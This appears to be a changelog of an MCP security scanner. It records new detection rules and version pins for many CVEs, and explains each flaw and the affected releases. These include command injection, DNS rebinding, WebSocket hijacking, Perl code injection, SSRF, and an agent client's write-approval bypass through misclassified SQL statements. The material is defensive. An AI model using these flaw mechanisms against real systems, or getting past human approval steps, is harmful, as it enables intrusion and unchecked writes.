**code-review-mcp-server gets `AAK-MCP-CODEREVIEW-CVE-2026-68934-001`: npm
`code-review-mcp-server` below 1.5.3, HIGH.** GHSA-jq3q-62jc-fqq9: `folderPath` and `baseBranch`
reach `execSync` command strings. Read in the npm tarballs: every release from 1.0.0 to 1.5.1
imports `execSync` and builds the `git -C` string, and 1.5.3, the next release on npm, imports
`execFileSync` alone. `latest` was 1.5.3, so a stated version is required. The package is not on
PyPI.

### CVE-2026-129875 (#1259): new image pin 2026-11-25

**REBUILD gets `AAK-MCP-REBUILD-CVE-2026-129875-001`: the Docker Hub image `getrebuild/rebuild`
from 4.5.0, `latest` included, HIGH, with no fixed release.** The MCP `QueryRecords` tool filters on
`User.password` and answers with a count, so a low-privileged user recovers the administrator's
hash. NVD says 4.5.0 through 4.5.4, the newest release on the day it was reported. Read in the
source at each tag: `QueryRecords.java` is absent at 4.4.11 and the same blob (7bb996df) at 4.5.0,
4.5.3, 4.5.4 and 4.5.5; `AdvFilterParser.java`, the other file the record cites, is the same blob
(dbcc46d2) from 4.5.3 to 4.5.5. 4.5.5 (2026-11-16) changes neither, and the 4.5.6 commit (1c2a986d,
2026-11-25, no tag or image yet) changes only how the parser reads dates. So the range runs past
NVD's, the floor is the number after 4.5.6, and the rule says the flaw was read and not run. Docker
Hub has 4.5.0 to 4.5.3 and 4.5.5, and `latest` was the 4.5.5 digest. npm's and PyPI's `rebuild` are
other projects.

### CVE-2026-119790 (#1262): left to the advisory feed

**Next.js's `use cache` disclosure gets no pin.** GHSA-mfr8-8qww-v76h, `next` from 16.3.0 below
16.4.5: a cached value for one root param is stored for others after a race with
`unstable_cache()`. It is in the page cache, not in the dev server's MCP endpoint
`AAK-MCP-NEXTJS-CVE-2026-94486-001` is about, so that rule's floor does not move, as with the
`next` records of 2026-11-11. `AAK-KNOWN-VULN-001` reports a lockfile on 16.3.0 to 16.4.4 at MEDIUM
after `aak update`, measured with OSV's record; the bundled feed does not hold it.

### CVE-2026-129236 (#1261) and CVE-2026-129235 (#1264): out of scope

**Kubeshark's two MCP flaws are in its CLI, which no file AAK reads pins.** GHSA-8vf2-hxg5-crqh
(`pod_regex` reaches `kubeshark tap` with no end-of-options marker) and GHSA-gj7r-p794-hhq5
(`download_file` writes to any destination), 53.1.0 below 53.4.0. The CLI installs through
Homebrew, Chocolatey, an install script and release assets, and the documented launch is
`kubeshark mcp`, a program on PATH with no version. The images Docker Hub carries under these
release numbers (`hub`, `worker`, `front`) do not hold `cmd/mcpRunner.go`, and `kubeshark/kubeshark`
stops at 37.0. OSV ranges the Go module by pseudo-version, so a go.mod that requires
`github.com/kubeshark/kubeshark` inside the range is reported by `AAK-KNOWN-VULN-001` after
`aak update`, which is measured, though the module's only tag is v0.0.1.

### CVE-2026-125771 (#1258): out of scope

**MCP Server for WordPress (AtlasMCP) is out of scope, non-pinnable**, on the basis of #1215: the
same wordpress.org plugin, `ai-workflow-automation-ai-agent-hub`, installed into a WordPress site,
on neither npm nor PyPI, with no file AAK reads stating its version. Patchstack gives up to and
including 2.0.3.

### CVE-2026-123142 (#1267): new image pin 2026-11-25

**GitLab gets `AAK-MCP-GITLAB-CVE-2026-123142-001`: the Docker Hub images `gitlab/gitlab-ce` and
`gitlab/gitlab-ee` from 18.4 below 19.3.9, 19.4 below 19.4.8 and 19.5 below 19.5.6, MEDIUM.** A user
holding an MCP-scoped OAuth token could change the state of issues and merge requests, approving
and merging included. GitLab's 19.5.6 patch release lists it under the GitLab MCP server, so it is
the app's own MCP code, which is the line the self-hosted apps of 2026-11-11 drew (SiYuan, Dagu and
the rest are pinned by image tag). #831 ruled an earlier GitLab scope flaw, CVE-2026-92874, out of
scope on 2026-09-30 because nothing in a repository states the instance's version; a compose file
that names `gitlab/gitlab-ce:19.5.5-ce.0` does, so that reason no longer holds. CVE-2026-92874 keeps
its row and is not added to this rule. The ranges are GitLab's record's and were not read in the
source. Docker Hub tags each release `X.Y.Z-ce.0` or `X.Y.Z-ee.0`, with no two-part tags, and
`latest` was the 19.6.2 digest on both images, fixed. The Linux packages and the Helm chart state
no version AAK reads.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-125771 | 7.2 | MCP Server for WordPress (wordpress.org plugin `ai-workflow-automation-ai-agent-hub`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 2.0.3. | #1258 |
| CVE-2026-129875 | 8.8 | REBUILD (image `getrebuild/rebuild`) | **New image pin** `AAK-MCP-REBUILD-CVE-2026-129875-001` (HIGH): from 4.5.0, `latest` included, no fixed release. NVD stops at 4.5.4; the two files it cites are unchanged in 4.5.5. | #1259 |
| CVE-2026-115563 | 7.5 | `mcp` (PyPI) | **New pin** `AAK-MCP-SDK-CVE-2026-115563-001` (HIGH): 1.9.1 up to 1.30.0 and 2.0.0 up to 2.2.0, a stated version required. | #1260 |
| CVE-2026-129236 | 7.2 | Kubeshark (the CLI) | **Out of scope**, non-pinnable: a binary launched as `kubeshark mcp`. A go.mod requiring the module is read by `AAK-KNOWN-VULN-001` after `aak update`. Fixed in 53.4.0. | #1261 |
| CVE-2026-119790 | 6.3 | `next` (npm) | No new rule, no new pin. Reported by `AAK-KNOWN-VULN-001` after `aak update`: 16.3.0 up to 16.4.5, measured. Not the dev server's MCP endpoint. | #1262 |
| CVE-2026-126816 | 5.5 | `awslabs.aws-pricing-mcp-server`, `awslabs.cost-analysis-mcp-server` (PyPI) | **New pin** `AAK-MCP-AWSPRICING-CVE-2026-126816-001` (MEDIUM): the first below 1.0.31 with a stated version, the second at any version. | #1263 |
| CVE-2026-129235 | 5.3 | Kubeshark (the CLI) | **Out of scope**, on the same basis as CVE-2026-129236. Fixed in 53.4.0. | #1264 |
| CVE-2026-126681 | 5.5 | `awslabs.timestream-for-influxdb-mcp-server` (PyPI) | **New pin** `AAK-MCP-TIMESTREAM-CVE-2026-126681-001` (MEDIUM): 0.0.12 up to 0.0.19, a stated version required. | #1265 |
| CVE-2026-68934 | 8.7 | `code-review-mcp-server` (npm) | **New pin** `AAK-MCP-CODEREVIEW-CVE-2026-68934-001` (HIGH): below 1.5.3, a stated version required. | #1266 |
| CVE-2026-123142 | 4.3 | GitLab CE/EE (images `gitlab/gitlab-ce`, `gitlab/gitlab-ee`) | **New image pin** `AAK-MCP-GITLAB-CVE-2026-123142-001` (MEDIUM): 18.4 up to 19.3.9, 19.4 up to 19.4.8, 19.5 up to 19.5.6, on the vendor's ranges. | #1267 |

CVSS is NVD's CVSS 3.1 score where it has one, and its CVSS 4.0 score for CVE-2026-119790 and
CVE-2026-68934, which have no other.

## 2026-11-20 (v0.6.37): two records the watcher has not filed, DNS rebinding on an MCP server's management routes and Node WebSocket bridges with no Origin check, two new rules

NVD published CVE-2026-132121 on 18 Nov and CVE-2026-77359 on 19 Nov, and the watcher has filed
neither. Each is read here against NVD's API record and the project's source at its git tags, on
2026-11-20, and NVD text is quoted from the API records. Neither is a version pin alone: each is a
server that checks the browser's origin in one place and not in another, a shape other servers
share, so each gets a code rule, measured on firing and silent fixtures
(tests/test_dns_rebind_management_routes.py, tests/test_websocket_server_ws_node.py).

### CVE-2026-77359: new rule 2026-11-20

**jupyter-mcp-server's management routes get `AAK-DNS-REBIND-003` (CRITICAL).** NVD: before 1.0.3,
standalone streamable-http mode "validates Host and Origin values for /mcp but does not apply the
same browser-origin controls to the state-changing /api/connect and /api/stop management routes",
so a page that rebinds its name to the listener replaces the runtime and document URLs and stops
the kernel. In the source, 1.0.2's server.py registers both as FastMCP `custom_route` routes on the
app that serves `/mcp`, where the SDK's check, which runs inside the MCP transport, never sees them;
the rule fires there on line 143 and names both. 1.0.3 (the project's PR 262, "Protect management
routes") puts a middleware in front of them that reads each request's Host and Origin, and the rule
is silent. It reads any file that serves MCP over HTTP as `AAK-DNS-REBIND-001` does, protected or
not, and reports the POST, PUT, PATCH and DELETE routes beside the MCP endpoint that no Host or
Origin read, host allow-list on their app, or credential on the route covers. The `jupyter-mcp-server`
package on PyPI is not pinned: a project that installs 1.0.2 and runs it, without its source in the
tree, gets no finding. CVSS 4.0 9.3, NVD's only metric.

### CVE-2026-132121: new rule 2026-11-20

**Node `ws` servers with no Origin check get `AAK-WEBSOCKET-SERVER-002` (HIGH, CRITICAL beside a
`child_process` call).** NVD: Supergateway 2.4.0 through 4.2.2 "contains a cross-site WebSocket
hijacking vulnerability in stdio-to-WebSocket mode", so a page opens `/message`, "even against
localhost-bound gateways", and calls the wrapped stdio MCP server's tools. In the source, 2.4.0,
3.4.3, 4.0.0 and 4.1.0 build `new WebSocketServer({ path, server })` in src/server/websocket.ts
with no `verifyClient`, and 4.2.0 to 4.2.2 add `...(verifyClient ? { verifyClient } : {})`, whose
caller passes a check of an API key that lets every request through when no key is configured, the
default. The rule fires HIGH on websocket.ts in all seven releases: the stdio server is spawned in
another file, src/gateways/stdioToWs.ts, and CRITICAL needs the `child_process` call in the file
that builds the server. There is no fixed release. The `supergateway` package is not pinned, so an
MCP config that launches it with `npx` gets no finding from this rule.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-77359 | 9.3 | `jupyter-mcp-server` (PyPI) | **New rule** `AAK-DNS-REBIND-003` (CRITICAL): state-changing routes beside an MCP endpoint that no Host or Origin check, allow-list or credential covers; fires on 1.0.2's server.py, silent on 1.0.3's. | not filed |
| CVE-2026-132121 | 8.1 | `supergateway` (npm) | **New rule** `AAK-WEBSOCKET-SERVER-002` (HIGH; CRITICAL when the same file starts processes): a Node `ws` server with no `verifyClient`, or one set only when a caller passes it; fires on src/server/websocket.ts from 2.4.0 to 4.2.2. | not filed |

CVSS is NVD's CVSS 3.1 score where it has one, and its CVSS 4.0 score for CVE-2026-77359, which has
no other.

## 2026-11-14 (v0.6.37): #1238 to #1241 and a fifth pgEdge advisory, two records on the server image rule, a new rule for its bundled clients and one for plperl tools

The watcher filed #1238 to #1241 on 12 Nov: four records GitHub's CNA published for the pgEdge
Postgres MCP Server, each fixed in 1.1.0. Each is read here against NVD's API record, its CVE
record, the repository's advisory, OSV, the published images and the source at each git tag, all
on 2026-11-14, and NVD text is quoted from the API records. The server is Go, on neither npm nor
PyPI. Its go.mod declares the module `pgedge-postgres-mcp`, and `go get` of the repository's path
fails because the declared path differs, so no go.mod can require it. Each release ships archives
and three GHCR images built from one commit, which their labels name: the server,
`ghcr.io/pgedge/postgres-mcp`, and the two MCP clients the project bundles, the agent CLI
`ghcr.io/pgedge/nla-cli` and the web client `ghcr.io/pgedge/nla-web`. Docker Hub has none of the
three. NVD's CNA data names the product with a bare range and no packageURL, so `nvd_feed` keeps
none of the four; OSV holds each only as an NVD import with git ranges, and the bundled advisory
feed holds none, so only the image rules report them. Each claim is measured with the scanner on
a firing fixture and a negative one (tests/test_cve_batch_2026_11_14_pgedge.py). Reading the
repository's advisories turned up a fifth, GHSA-jf8q-vh2f-mhq4, which has no CVE id and which the
watcher has not filed; it affects 1.1.0, the newest release, and gets a rule of its own.

### CVE-2026-126196 (#1238) and CVE-2026-126197 (#1239): on the pgEdge server rule 2026-11-14

**The two server records join `AAK-MCP-PGEDGE-CVE-2026-125320-001`, the image
`ghcr.io/pgedge/postgres-mcp` below 1.1.0, HIGH, with no range change.** NVD on CVE-2026-126196:
"Prior to 1.1.0, query_database on a read_only connection could send unrecognized statements
through pgx Exec without bind parameters, selecting PostgreSQL's simple query protocol and
allowing multiple semicolon-separated statements in one request." On CVE-2026-126197: "Prior to
1.1.0, custom pl-do tools interpolated JSON arguments into a PostgreSQL DO block delimited by
fixed dollar-quote tags." Their CVE records cite GHSA-j7mp-839j-jrm7 and GHSA-r5pp-jx86-r6r9, the
two advisories the 0.6.35 section below put on that rule while they had no CVE id, and GitHub's
advisory API now gives each its CVE id. The rule has reported every affected tag since 0.6.35, so
only its references change. Re-read in the source today: 1.0.0 (67121476) sends a statement it
does not take for a read, on a read-only connection, to `tx.Exec` after a separate
`SET TRANSACTION READ ONLY`, and puts a `pl-do` tool's arguments inside a fixed dollar-quote tag;
1.1.0-beta1 (b971c413) sets the access mode on `BEGIN`, sends read-only statements through
`tx.Query` and draws the tags per call (`newDollarQuoteTags`). The `tx.Exec` path and `pl-do`
tools both first ship in 1.0.0-beta3, so 1.0.0-beta2, the first image, has neither route, reads as
1.0.0 and is reported, as the rule already says. `latest` and `1.1` were the 1.1.0 digest on
2026-11-14. The rule's description, limitations and evidence now name both CVE ids beside their
GHSA ids, which stay as incident references.

### CVE-2026-126199 (#1241) and CVE-2026-126198 (#1240): new image pin 2026-11-14

**The bundled clients get `AAK-MCP-PGEDGE-CVE-2026-126199-001`: the images
`ghcr.io/pgedge/nla-cli` and `ghcr.io/pgedge/nla-web` below 1.1.0, MEDIUM.** NVD on
CVE-2026-126199: "Prior to 1.1.0, the bundled CLI and web clients classified query_database
statements only by their first keyword before deciding whether to display a write
confirmation." On CVE-2026-126198, the clients "decided whether to request write confirmation by
checking only for the query_database tool name instead of server-published write annotations."
Both clients run an LLM agent against the server over MCP, and on a connection with
`allow_writes` each asks the user before a write the model requests. GHSA-5gmh-9683-hhq9 lists
`SELECT ... INTO`, a data-modifying common table expression behind a leading `WITH`, and
`EXPLAIN ANALYZE` of a write as statements taken for reads that ran unasked, and
GHSA-v44x-hxg7-5cgc custom `pl-do`, `pl-func` and writing `sql` tools, which were never asked
about. The vendor calls the prompt a feature of the bundled clients and not a server control,
since any other MCP client holding a token calls the same tools unprompted. It is still the human
approval step of an agent, the step a model steered by retrieved content gets past, so it is in
scope as an approval bypass in an agent client, as Codex's parser desync and obsidian-tc's
declined elicitation were, and the artifact a deployment names is the client image. The server
image holds neither client, so the records cannot join the HIGH server rule without reporting
client images under server flaws they do not have; they get a rule of their own at
CVE-2026-126199's MEDIUM.

Checked in the source at the commit each image's label names. No tag before 1.0.0 has the prompt:
`internal/chat/query_classify.go`, `web/src/utils/queryClassify.js` and
`WriteQueryConfirmDialog.jsx` are absent at 1.0.0-beta3a (f1bb9986). 1.0.0 (67121476) adds them,
and both clients prompt only for `query_database`, and only when the statement's first keyword is
not a read; 1.0.0-test1 (cc13a18a, June) is the same. The fixes, c86d5cbe (#198, 28 Jul) and
310c0280 (#233, 7 Aug), are both in 1.1.0-beta1 (b971c413), which classifies the statement with
comments removed and literals blanked, and prompts for any tool whose `readOnlyHint` is false. The
CVE-2026-126198 fix needs the server too: a 1.1.0 client treats a tool with no annotation as
read-only, and only a 1.1.0 server annotates writing custom tools. So the remediation says to run
all three images at 1.1.0, and the limitations say a 1.1.0 client beside an older server is left
to the server rule. The two records cover the same releases with the same fix, so the LOW one
joins the MEDIUM rule, whose range covers every release it affects. The image tags start at
1.0.0-alpha3, and every pre-release reads as 1.0.0. From 1.0.0-beta2 they run every write on an
`allow_writes` connection unasked, and before it no connection allows writes, so none has a prompt
to misjudge; the advisories name every pre-release, and the rule reports them and says so.
`latest` and `1.1` were the 1.1.0 digest of both images on 2026-11-14, so an untagged reference,
the deploy guide's own, is not reported. The rule reads the tag, not `allow_writes`, so a
deployment that never enables writes is reported though PostgreSQL refuses the writes there.

### GHSA-jf8q-vh2f-mhq4 (not filed): new image pin 2026-11-14

**Perl code injection through `plperl` and `plperlu` tools gets `AAK-MCP-PGEDGE-PLPERL-001`: the
image `ghcr.io/pgedge/postgres-mcp` below 1.2.0, `latest` included, HIGH.** The repository
advisory, published on 11 Nov with no CVE id and no NVD record: a custom `pl-do` tool written in
`plperl` or `plperlu` embedded its JSON arguments in the generated Perl as a double-quoted literal
made with Go's `%q`, which escapes double quotes and backslashes but not `$` or `@`, so an argument
value holding an interpolated expression ran as Perl. Under `plperl` that code can run any SQL the
connecting role may; under `plperlu` it runs as the database server's operating-system user,
commands included, whatever the transaction's read-only mode. It is a separate flaw from
CVE-2026-126197, the dollar-quote injection fixed in 1.1.0, and 1.1.0 still has it. The advisory
gives "<= 1.1.0" and names 1.1.1 as patched, but no 1.1.1 tag, release, branch or image exists on
2026-11-14. Checked in the source at the commit each image's label names: `pl-do` tools in both
Perl languages first ship in 1.0.0-beta3, whose wrapper passes the arguments through `%q`; 1.0.0
(67121476) and 1.1.0 (25c2aaed) do the same in `wrapPLDOPerl` and `wrapPLDOPerlu`; the fix,
80d4c02c (11 Nov, `perlSingleQuote`, a single-quoted literal with backslashes and single quotes
escaped), is in 1.2.0-beta1 (d3030c38) and in no other tag. So the floor is 1.2.0: AAK folds a
pre-release into its release, 1.2.0-beta1 reads as 1.2.0 and is not reported, and the 1.1.0 betas
and release candidate read as 1.1.0 and are. `latest` and `1.1` were the 1.1.0 digest on
2026-11-14, so an untagged reference is reported too; `latest-with-kb`, the same build, states no
version and is not. The 1.1.0 rule is HIGH too, but raising its floor would report the 1.1.0
releases under five flaws they do not have, so this is a rule of its own, and tags below 1.1.0 fire
both. The flaw needs a `pl-do` tool in a Perl
language that the connection's `allowed_pl_languages` admits (the default admits only `plpgsql`);
the rule reads the tag, not that configuration, and says so, and it says that a 1.1.1 carrying the
fix would be reported until the floor moves. HIGH, from GitHub's CVSS 3.1 8.8. OSV has no record,
and nothing names a package a feed can match.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-126196 | 8.1 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | **Joins** `AAK-MCP-PGEDGE-CVE-2026-125320-001` (HIGH), no range change: tags below 1.1.0, reported since 0.6.35 as GHSA-j7mp-839j-jrm7. | #1238 |
| CVE-2026-126197 | 8.8 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | **Joins** `AAK-MCP-PGEDGE-CVE-2026-125320-001` (HIGH), no range change: tags below 1.1.0, reported since 0.6.35 as GHSA-r5pp-jx86-r6r9. | #1239 |
| CVE-2026-126198 | 3.1 | `ghcr.io/pgedge/nla-cli`, `ghcr.io/pgedge/nla-web` (GHCR) | **Joins** `AAK-MCP-PGEDGE-CVE-2026-126199-001`, reported at MEDIUM: the same tags, below 1.1.0. | #1240 |
| CVE-2026-126199 | 6.8 | `ghcr.io/pgedge/nla-cli`, `ghcr.io/pgedge/nla-web` (GHCR) | **New image pin** `AAK-MCP-PGEDGE-CVE-2026-126199-001` (MEDIUM): tags below 1.1.0, beside the HIGH server rule. | #1241 |
| GHSA-jf8q-vh2f-mhq4 | 8.8 | `ghcr.io/pgedge/postgres-mcp` (GHCR) | **New image pin** `AAK-MCP-PGEDGE-PLPERL-001` (HIGH): tags below 1.2.0, `latest` included; the fix is published only in the 1.2.0-beta1 pre-release, which is not reported. | not filed |

A GHSA id stands in the CVE column where the advisory has no CVE id. CVSS is each record's CVSS
3.1 score from GitHub, which NVD carries as its only metric for the four CVEs.

## 2026-11-14 (v0.6.37): eight held IBM ContextForge records, a new rule for three fixed in 1.1.1, five more on the 1.1.0 rule

IBM published eight ContextForge MCP Gateway records on 13 Nov, each with a security
bulletin that names the fixed release, and the watcher held all eight behind its cap. Each
is read here against NVD's API record, its CVE record, IBM's bulletin, OSV and the PyPI
wheels of `mcp-contextforge-gateway` 0.5.0, 0.6.0, 0.7.0, 0.8.0, 0.9.0, 1.0.0, 1.0.7,
1.0.7.post20260921, 1.0.8, 1.0.9, 1.0.11, 1.1.0 and 1.1.1, all on 2026-11-14, and NVD text is
quoted from the API records. NVD has all eight awaiting analysis, with IBM's CVSS 3.1 score
as the Primary metric and no CPE configuration. The project's repository has no advisory for
any of them, OSV has no record of any and none for the package at 1.0.11 or 1.1.0, and IBM's
CNA data names the product with a bare version range and no packageURL, which no reviewed
row of the CNA map maps, so the advisory feed holds none of them, after `aak update` either.
Five are MEDIUM, fixed in 1.1.0 and inside the range of the 1.1.0 rule, so they join it;
three are fixed only in 1.1.1, two of them HIGH, and get a rule of their own. Each is
measured with the scanner on a firing fixture and a negative one
(tests/test_cve_batch_2026_11_14_contextforge.py).

### CVE-2026-110279, CVE-2026-110278 and CVE-2026-110189 (not filed): new pin 2026-11-14

**IBM ContextForge gets `AAK-MCP-CONTEXTFORGE-CVE-2026-110279-001`: PyPI
`mcp-contextforge-gateway` and the `ghcr.io/ibm/mcp-context-forge` image from 0.8.0 below
1.1.1, HIGH.** NVD, CVE-2026-110279: "IBM ContextForge MCP Gateway 1.0.0 through 1.1.0 is
vulnerable to improper credential handling because the X-Upstream-Authorization request
header can override the gateway-managed upstream credential for OAuth (authorization_code
and client_credentials), bearer and basic authenticated gateways." IBM's bulletin (node
7296490) gives CVSS 3.1 8.1, names v1.1.1 as the fix and cites IBM/mcp-context-forge#7341.
The gateway builds the upstream request's headers from the credential it manages, a stored
per-user OAuth token, a client-credentials token or the gateway's bearer, basic or custom
headers, and then `get_passthrough_headers` renames a client's `X-Upstream-Authorization` to
`Authorization` over it, ahead of the `ENABLE_HEADER_PASSTHROUGH` check, so an authenticated
user makes the upstream server act under a credential of their choosing while the gateway's
audit trail names only them. Checked in the wheels: the rename is in 0.8.0, 0.9.0, 1.0.0,
1.0.7.post20260921, 1.0.11 and 1.1.0, and 0.8.0's tool invocation sets the gateway's OAuth or
stored credential and then calls it with the client's headers; 0.7.0 has no such header;
1.1.1 drops it for a gateway whose auth type is `oauth`, `bearer`, `basic` or `authheaders`
and logs a warning. #7341 merged on 3 Nov and is in v1.1.1 and not in v1.1.0.

NVD, CVE-2026-110278: "IBM ContextForge MCP Gateway 1.0.0 through 1.1.0 could allow an
attacker to replay identity propagation claims signatures or expose sensitive user identity
information to third-party MCP servers due to static signature payloads and missing
per-gateway configuration checks during tool invocation." IBM's bulletin (node 7296489)
gives CVSS 3.1 7.4, names v1.1.1 and cites #7329. With identity propagation on, two tool
invocation paths and a resource read path call `build_identity_headers` without the gateway,
so a server whose per-gateway setting turns propagation off still receives the user's id,
email, groups and teams, and, where claims are signed, an HMAC over the user id and email
alone. Checked in the wheels: identity propagation and its per-gateway column arrive in
1.0.0, and 0.9.0 has neither; 1.0.0 to 1.1.0 have the calls without the gateway, and 1.1.1
passes the gateway's setting on all three. 1.1.1 still signs only the user id and email;
#7329's timestamp binding is for the webhook notification plugin's HMAC, outside the
package and off by default (`hmac_include_timestamp`). The rule's remediation says not to
take the identity signature as proof that a request is fresh.

NVD, CVE-2026-110189: "IBM ContextForge MCP Gateway 1.0.8 through 1.0.11, and v1.1.0 is
vulnerable to denial of service due to an incomplete denylist in the jq filter guard module
(CWE-184)." IBM's bulletin (node 7296697) gives CVSS 3.1 6.5 and names v1.1.1. 1.0.8 added
`utils/jq_guard.py` (1.0.7 has no guard, the gap CVE-2026-18486 named, below the 1.0.9
rule's floor), and its denylist is the same file in 1.0.8, 1.0.9, 1.0.11 and 1.1.0; 1.1.1
adds `halt`, `halt_error`, `builtins` and `while`, `until`, `recurse`, `recurse_down`,
`foreach` and `repeat`. 1.0.7.post20260921 has no guard either.

All three are fixed only in 1.1.1, above the 1.1.0 floor of
`AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001`, a MEDIUM rule, so raising that floor would report
1.1.0 under the six flaws it fixes, and two of the three are HIGH; they get a rule of their
own at HIGH, as Penpot's bridge CVE did beside its CRITICAL pin. The jq record is MEDIUM but
shares the fix and sits inside the range, so it joins the HIGH rule, as Langflow's lower
records did, rather than a second rule reporting 1.0.8 to 1.1.0 twice. The range starts at
0.8.0, where the wheels show the header rename, as the 1.1.0 rule's starts where the wheels
show its precondition; IBM's bulletins start at 1.0.0, its supported line, and the rule's
text says 0.8.0 and 0.9.0 are reported under the identity and jq records too. An image row
reads tags from 0.8.0 below 1.1.1; on 2026-11-14 `latest` was the v1.1.1 digest, whose label
names the v1.1.1 tag's commit (dbc643be), fixed, and PyPI's `latest` is 1.1.1, so a stated
version is required. IBM's workaround until the upgrade, removing the header at a reverse
proxy and setting `IDENTITY_PROPAGATION_ENABLED=false`, is in the remediation.

### CVE-2026-110178, CVE-2026-110194, CVE-2026-110195, CVE-2026-110199 and CVE-2026-94407 (not filed): on the 1.1.0 rule 2026-11-14

**Five MEDIUM records fixed in 1.1.0 join `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001`, 0.7.0
below 1.1.0, MEDIUM.** Each bulletin names 1.0.0 through 1.0.11 and the fix as v1.1.0, the
release that fixed CVE-2026-18484, and each flaw sits inside that rule's range, so a second
rule would report the same releases twice. The rule's title, description, remediation,
`cve_references` and image evidence now name all six, its range does not move, and it maps
to MCP07 and ASI03 as well.

NVD, CVE-2026-110178: "A remote authenticated attacker holding a team-scoped `admin.import`
permission can overwrite the endpoint URL, request headers, and authentication credentials
of public tools, resources, and prompts owned by other tenants by sending a crafted POST
request to `/v1/import` with `conflict_strategy=update`." Bulletin 7296701, CVSS 3.1 4.1. In
1.0.0 to 1.0.11 the import's bulk registration finds a public entry by name and updates it
with no owner check; 1.1.0 passes the importing user and updates only what they own. 0.7.0
to 0.9.0 update a conflicting tool through `update_tool` without the caller, which skips
the owner check too, and 0.6.0 has the import but no teams, so no other tenant.

NVD, CVE-2026-110194: "IBM ContextForge MCP Gateway 1.0.0 through 1.0.11 is vulnerable to
server-side request forgery (SSRF)." Bulletin 7296696, CVSS 3.1 5.4, says the endpoints
Dynamic Client Registration reads from an authorization server's metadata are not checked
before the gateway sends requests to them. `dcr_service.py` arrives in 0.8.0, and 0.8.0,
1.0.0 and 1.0.11 post to the metadata's `registration_endpoint` as they read it; 1.1.0
requires the issuer's origin, checks the URL against the outbound policy and connects to
the address it resolved.

NVD, CVE-2026-110195: "an insufficiently specific cache key in the RFC 8693 token exchange
cache, enabling reuse of cached upstream bearer tokens across different credentials
belonging to the same user." Bulletin 7296695, CVSS 3.1 5.4. `token_exchange_cache.py` is in
1.0.7 and 1.0.11 and not in 1.0.0, and keys a token by gateway, user and audience; 1.1.0 adds
the inbound JWT to the key.

NVD, CVE-2026-110199: "IBM ContextForge MCP Gateway 1.0.0 through 1.0.11 is vulnerable to
cross-site scripting." Bulletin 7296694, CVSS 3.1 4.8, describes a mutation-XSS bypass of the
client-side sanitizer in the dashboard's notifications, which come from the page URL. From
0.8.0 `admin.html` decodes the `error` and `success` parameters into the banner's
`innerHTML` (0.7.0 has no such banner); 1.1.0 maps an error code to a fixed message and sets
it as text.

NVD, CVE-2026-94407: "An authenticated user with tool-registration privileges can embed
catastrophically backtracking regex patterns in a tool's JSON Schema `pattern` field."
Bulletin 7296667, CVSS 3.1 6.5. The gateway validates a tool's results against its output
schema from 0.9.0 (0.8.0 does not) and its arguments against its input schema from 1.0.9,
with no time bound; 1.1.0's `utils/safe_jsonschema.py` validates a schema that holds a
`pattern` or `patternProperties` in a worker under a time limit. 0.6.0 and older build each
prompt's argument schema themselves, with no pattern.

The 1.1.0 rule therefore reports DCR, the banner and the token cache from 0.7.0 and schema
validation from 0.7.0 too, before those features arrived; its limitations say so, as the
1.0.9 rule's text says which of its records reach which releases. Measured with the scanner:
1.0.9 and 1.0.11 in a requirements file and the v1.0.0 and v1.0.11 image tags fire the rule,
and 1.1.0 and v1.1.0 do not; 1.1.0 still gets the new HIGH rule above. IBM's workarounds (keep `admin.import` for platform
administrators, `DCR_ALLOWED_ISSUERS` or `DCR_ENABLED=false`, no token exchange from the
inbound user JWT across credentials with different upstream rights) are in the remediation.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-110279 | 8.1 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **New pin** `AAK-MCP-CONTEXTFORGE-CVE-2026-110279-001` (HIGH): 0.8.0 up to 1.1.1, a stated version required. | not filed |
| CVE-2026-110278 | 7.4 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **On the new pin** `AAK-MCP-CONTEXTFORGE-CVE-2026-110279-001` (HIGH): fixed in 1.1.1; identity propagation arrives in 1.0.0. | not filed |
| CVE-2026-110189 | 6.5 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **On the new pin** `AAK-MCP-CONTEXTFORGE-CVE-2026-110279-001` (HIGH): 1.0.8 to 1.1.0, fixed in 1.1.1, inside its range. | not filed |
| CVE-2026-110178 | 4.1 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **Joins** `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001` (MEDIUM), no range change: fixed in 1.1.0. | not filed |
| CVE-2026-110194 | 5.4 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **Joins** `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001` (MEDIUM), no range change: fixed in 1.1.0. | not filed |
| CVE-2026-110195 | 5.4 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **Joins** `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001` (MEDIUM), no range change: fixed in 1.1.0. | not filed |
| CVE-2026-110199 | 4.8 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **Joins** `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001` (MEDIUM), no range change: fixed in 1.1.0. | not filed |
| CVE-2026-94407 | 6.5 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **Joins** `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001` (MEDIUM), no range change: fixed in 1.1.0. | not filed |

CVSS is each record's CVSS 3.1 score from IBM, NVD's Primary metric, and the same score
IBM's bulletin states.

## 2026-11-14 (v0.6.37): the six dated deferrals and Penpot's npm fix, one new pin, five out of scope

Six issues carried `cve-deferred` with a 2026-11-25 target: #850, #1097, #1107, #1110, #1114
and #1144. Each is re-read here against NVD's API record, its CVE record, OSV, the upstream
repository and the registries, all on 2026-11-14, and NVD text is quoted from the API
